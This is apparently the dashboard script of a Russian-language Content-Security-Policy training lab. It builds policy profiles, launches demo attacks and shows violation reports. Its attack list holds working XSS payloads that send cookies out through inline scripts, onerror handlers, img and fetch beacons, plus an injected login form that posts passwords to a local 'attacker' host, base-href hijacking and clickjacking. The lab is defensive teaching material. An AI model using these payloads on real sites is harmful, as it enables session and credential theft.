'use strict';
/* Dashboard CSP-лабы: профили, policy builder, консоль атак, live-монитор нарушений. */

const TARGET = 'http://localhost:4100';
const ATK = 'http://localhost:3100';
const $ = (id) => document.getElementById(id);

// ---------------------------------------------------------------------------
// Профили и режим
// ---------------------------------------------------------------------------
let state = { profile: 'none', mode: 'enforce', custom: '' };

async function refreshState() {
  state = await (await fetch('/api/state')).json();
  renderState();
}
function renderState() {
  const box = $('profileBtns');
  box.innerHTML = '';
  for (const [id, name] of Object.entries(state.profiles)) {
    if (id === 'custom' && !state.custom) continue;
    const b = document.createElement('button');
    b.className = 'small-btn ' + (state.profile === id ? 'profile-active' : 'gray');
    b.textContent = name;
    b.addEventListener('click', () => applyProfile({ profile: id }));
    box.appendChild(b);
  }
  document.querySelectorAll('input[name="mode"]').forEach((r) => {
    r.checked = r.value === state.mode;
  });
  $('hdrName').textContent = state.mode === 'report-only'
    ? 'Content-Security-Policy-Report-Only' : 'Content-Security-Policy';
  $('policyPreview').textContent = state.example || '(заголовок не отправляется — CSP отключена)';
  syncCustomPreview();
}
async function applyProfile(body) {
  body.mode = document.querySelector('input[name="mode"]:checked').value;
  state = await (await fetch('/api/profile', {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body),
  })).json();
  renderState();
}
document.querySelectorAll('input[name="mode"]').forEach((r) =>
  r.addEventListener('change', () => applyProfile({})));

// ---------------------------------------------------------------------------
// Policy builder
// ---------------------------------------------------------------------------
const BUILDER = [
  { name: 'default-src', opts: [`'self'`, `'none'`], checked: [`'none'`] },
  { name: 'script-src', opts: [`'self'`, `'unsafe-inline'`, `'unsafe-eval'`, `{nonce}`, `https:`, ATK], checked: [`'self'`, `{nonce}`] },
  { name: 'style-src', opts: [`'self'`, `'unsafe-inline'`], checked: [`'self'`, `'unsafe-inline'`] },
  { name: 'img-src', opts: [`'self'`, `data:`, `*`], checked: [`'self'`] },
  { name: 'connect-src', opts: [`'self'`, `*`, ATK], checked: [`'self'`] },
  { name: 'form-action', opts: [`'self'`, `*`], checked: [`'self'`] },
  { name: 'base-uri', opts: [`'none'`, `'self'`], checked: [`'none'`] },
  { name: 'frame-ancestors', opts: [`'none'`, `'self'`], checked: [`'none'`] },
];

function buildCustomString() {
  return BUILDER.map((d) => {
    const sel = d.opts.filter((_, i) => d._boxes[i].checked);
    return sel.length ? `${d.name} ${sel.join(' ')}` : null;
  }).filter(Boolean).join('; ');
}
function syncCustomPreview() {
  $('customPreview').textContent = buildCustomString() + `; report-uri ${ATK}/api/csp-report`;
}
function renderBuilder() {
  const box = $('builder');
  for (const d of BUILDER) {
    const row = document.createElement('div');
    row.className = 'b-row';
    row.innerHTML = `<span class="b-name">${d.name}</span>`;
    d._boxes = d.opts.map((opt, i) => {
      const label = document.createElement('label');
      label.className = 'b-opt';
      const cb = document.createElement('input');
      cb.type = 'checkbox';
      cb.checked = d.checked.includes(opt);
      cb.addEventListener('change', syncCustomPreview);
      label.appendChild(cb);
      label.append(opt === '{nonce}' ? "'nonce-…' (подставляется)" : opt);
      row.appendChild(label);
      return cb;
    });
    box.appendChild(row);
  }
  syncCustomPreview();
}
$('applyCustom').addEventListener('click', () => applyProfile({ custom: buildCustomString() }));

// ---------------------------------------------------------------------------
// Атаки
// ---------------------------------------------------------------------------
const ATTACKS = [
  {
    id: 'inlineScript',
    title: '1. Inline <script> — кража cookie',
    refs: 'script-src · CWE-79 · OWASP A03',
    payload: `<script>new Image().src='${ATK}/attacker/collect?d=inline:'+encodeURIComponent(document.cookie)</script>`,
    how: 'both',
    expect: 'Без CSP / weak: скрипт выполняется, cookie появляется в «Перехваченном». basic/strict: блокирует script-src → отчёт в мониторе.',
  },
  {
    id: 'eventHandler',
    title: '2. Обработчик onerror= (inline event handler)',
    refs: 'script-src-attr · CWE-79',
    payload: `<img src=x onerror="new Image().src='${ATK}/attacker/collect?d=onerror:'+encodeURIComponent(document.cookie)">`,
    how: 'both',
    expect: 'Обработчики on* — тоже inline-скрипты: их блокирует script-src (без unsafe-inline). Отчёт придёт с директивой script-src-attr.',
  },
  {
    id: 'externalScript',
    title: '3. Внешний скрипт с сервера атакующего',
    refs: 'script-src · supply chain · CWE-829',
    payload: `<script src="${ATK}/attacker/evil.js"></script>`,
    how: 'both',
    expect: 'Без CSP грузится evil.js (крадёт cookie, меняет title). script-src с whitelist режет чужие origin — это и защита от скомпрометированных CDN.',
  },
  {
    id: 'imgExfil',
    title: '4. Эксфильтрация через <img>',
    refs: 'img-src · data exfiltration',
    payload: `<img src="${ATK}/attacker/collect?d=img-beacon">`,
    how: 'both',
    expect: 'Даже если скрипты заблокированы, <img> на чужой origin утёк данные маяком. img-src \'self\' это закрывает.',
  },
  {
    id: 'fetchExfil',
    title: '5. Эксфильтрация через fetch',
    refs: 'connect-src · CWE-200',
    payload: `<script>fetch('${ATK}/attacker/collect?d=fetch-beacon').catch(()=>{})</script>`,
    how: 'both',
    expect: 'connect-src — главный барьер эксфильтрации: без него XSS вывозит данные fetch/XHR/beacon, даже когда img-src закрыт.',
  },
  {
    id: 'evalDemo',
    title: "6. eval() и 'unsafe-eval'",
    refs: 'script-src · unsafe-eval · CWE-95',
    demo: `${TARGET}/?evalDemo=1`,
    expect: 'На странице доверенный скрипт (с nonce) пробует eval("2+2*3"). В strict — заблокирован (EvalError + отчёт), с unsafe-eval — выполнится. Проверьте и калькулятор на странице.',
  },
  {
    id: 'baseHijack',
    title: '7. Подмена <base href>',
    refs: "base-uri · CWE-79 · base-uri не наследуется от default-src!",
    payload: `<base href="${ATK}/attacker/">`,
    how: 'both',
    expect: 'После инъекции все относительные URL документа (форма, /static/app.js) резолвятся на origin атакующего. base-uri \'none\' блокирует тег. Важно: default-src НЕ покрывает base-uri — нужна явная директива.',
  },
  {
    id: 'formHijack',
    title: '8. Фишинговая форма (form-action)',
    refs: "form-action · CWE-79 · form-action не наследуется от default-src!",
    payload: `<form method="POST" action="${ATK}/attacker/collect"><input name="login" placeholder="Логин"> <input name="password" type="password" placeholder="Пароль"> <button>Войти</button></form>`,
    how: 'both',
    expect: 'Внедрённая форма отправит логин/пароль атакующему. form-action \'self\' блокирует сабмит (отчёт в мониторе). Профиль basic (только default-src) форму НЕ спасает.',
  },
  {
    id: 'clickjack',
    title: '9. Clickjacking (frame-ancestors)',
    refs: "frame-ancestors · CWE-1021 · не наследуется от default-src!",
    demo: `${ATK}/attacker/frame.html`,
    expect: 'Страница атакующего встраивает Target в iframe с кнопкой-ловушкой поверх «Отправить». frame-ancestors \'none\' — браузер откажется рендерить iframe и пришлёт отчёт.',
  },
];

function renderAttacks() {
  const box = $('attacks');
  for (const atk of ATTACKS) {
    const card = document.createElement('div');
    card.className = 'attack-card';
    const payloadHtml = atk.payload ? `<pre class="payload">${atk.payload.replace(/</g, '&lt;')}</pre>` : '';
    const btns = [];
    if (atk.how) {
      btns.push(`<button class="small-btn inject">Внедрить (stored)</button>`);
      btns.push(`<button class="small-btn gray reflect">Открыть (reflected)</button>`);
    }
    if (atk.demo) btns.push(`<button class="small-btn demo">Открыть демо</button>`);
    card.innerHTML = `
      <h3>${atk.title}</h3>
      <div class="refs">${atk.refs}</div>
      ${payloadHtml}
      <div class="btns">${btns.join('')}</div>
      <details><summary>Что смотреть</summary><p>${atk.expect}</p></details>`;
    card.querySelector('.inject')?.addEventListener('click', async () => {
      await fetch('/api/inject', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ text: atk.payload }),
      });
      window.open(`${TARGET}/`, '_blank');
    });
    card.querySelector('.reflect')?.addEventListener('click', () =>
      window.open(`${TARGET}/?q=${encodeURIComponent(atk.payload)}`, '_blank'));
    card.querySelector('.demo')?.addEventListener('click', () => window.open(atk.demo, '_blank'));
    box.appendChild(card);
  }
}

// ---------------------------------------------------------------------------
// Монитор нарушений
// ---------------------------------------------------------------------------
const EXPLAIN = {
  'script-src': 'Скрипт заблокирован: источник не разрешён script-src.',
  'script-src-elem': 'Внешний/элементный скрипт не из разрешённого источника.',
  'script-src-attr': "Inline-обработчик (onclick/onerror) — блокируется script-src без 'unsafe-inline'.",
  'style-src': 'CSS заблокирован (inline-стили или чужой stylesheet).',
  'style-src-attr': "Атрибут style=\"…\" заблокирован style-src без 'unsafe-inline'.",
  'img-src': 'Картинка на чужой origin заблокирована — закрыт канал утечки маяком.',
  'connect-src': 'fetch/XHR/beacon к стороннему origin заблокирован — главный барьер эксфильтрации.',
  'form-action': 'Отправка формы на чужой origin заблокирована.',
  'base-uri': 'Подмена <base> заблокирована.',
  'frame-ancestors': 'Страницу пытались встроить в iframe на чужом сайте — clickjacking отбит.',
  'font-src': 'Шрифт из неразрешённого источника.',
  'default-src': 'Запасное правило default-src заблокировало ресурс.',
};
function explain(directive) {
  const base = (directive || '').replace(/-(elem|attr)$/, '');
  return EXPLAIN[directive] || EXPLAIN[base] || 'Нарушение политики.';
}

function renderViolation(rep) {
  const r = rep.report || {};
  const directive = r['violated-directive'] || r['effective-directive'] || '?';
  const el = document.createElement('div');
  el.className = 'violation';
  el.innerHTML = `
    <div class="v-head">
      <span class="v-dir">${directive}</span>
      <span class="dim small">${new Date(rep.ts).toLocaleTimeString()}</span>
    </div>
    <div class="v-expl">${explain(directive)}</div>
    <pre class="v-raw">blocked-uri: ${r['blocked-uri'] || '(inline)'}
document-uri: ${r['document-uri'] || '—'}
source-file:  ${r['source-file'] || '—'}:${r['line-number'] ?? ''}
disposition:  ${r.disposition || '?'}</pre>`;
  $('violations').prepend(el);
  const hint = $('violations').querySelector('.dim.small');
  if (hint && hint.textContent.startsWith('Пока пусто')) hint.remove();
}

// ---------------------------------------------------------------------------
// Loot / журнал / SSE
// ---------------------------------------------------------------------------
function renderLoot(loot) {
  $('lootBox').textContent = loot.length
    ? loot.map((l) => `[${l.ts}] ${l.via}\n  ${JSON.stringify(l.data)}`).join('\n\n')
    : 'пусто';
}
function renderEvent(ev) {
  const el = document.createElement('div');
  el.className = `log-line type-${ev.type || 'http'}`;
  el.textContent = `${new Date(ev.ts).toLocaleTimeString()}  ${ev.from} → ${ev.to}  ${ev.title}`;
  el.title = ev.detail || '';
  $('eventLog').prepend(el);
}
function connect() {
  const es = new EventSource('/api/events');
  es.onmessage = (msg) => {
    const item = JSON.parse(msg.data);
    if (item.kind === 'history') {
      $('violations').innerHTML = '';
      $('eventLog').innerHTML = '';
      item.reports.forEach(renderViolation);
      item.events.forEach(renderEvent);
      renderLoot(item.loot);
    } else if (item.kind === 'violation') {
      renderViolation(item);
    } else if (item.kind === 'loot') {
      fetch('/api/loot').then((r) => r.json()).then(renderLoot);
    } else {
      renderEvent(item);
    }
  };
  es.onerror = () => setTimeout(connect, 2000);
}

$('openTarget').addEventListener('click', () => window.open(`${TARGET}/`, '_blank'));
$('resetBtn').addEventListener('click', async () => {
  await fetch('/api/reset', { method: 'POST' });
  $('violations').innerHTML = '<div class="dim small">Пока пусто.</div>';
  $('eventLog').innerHTML = '';
});

renderBuilder();
renderAttacks();
refreshState();
connect();
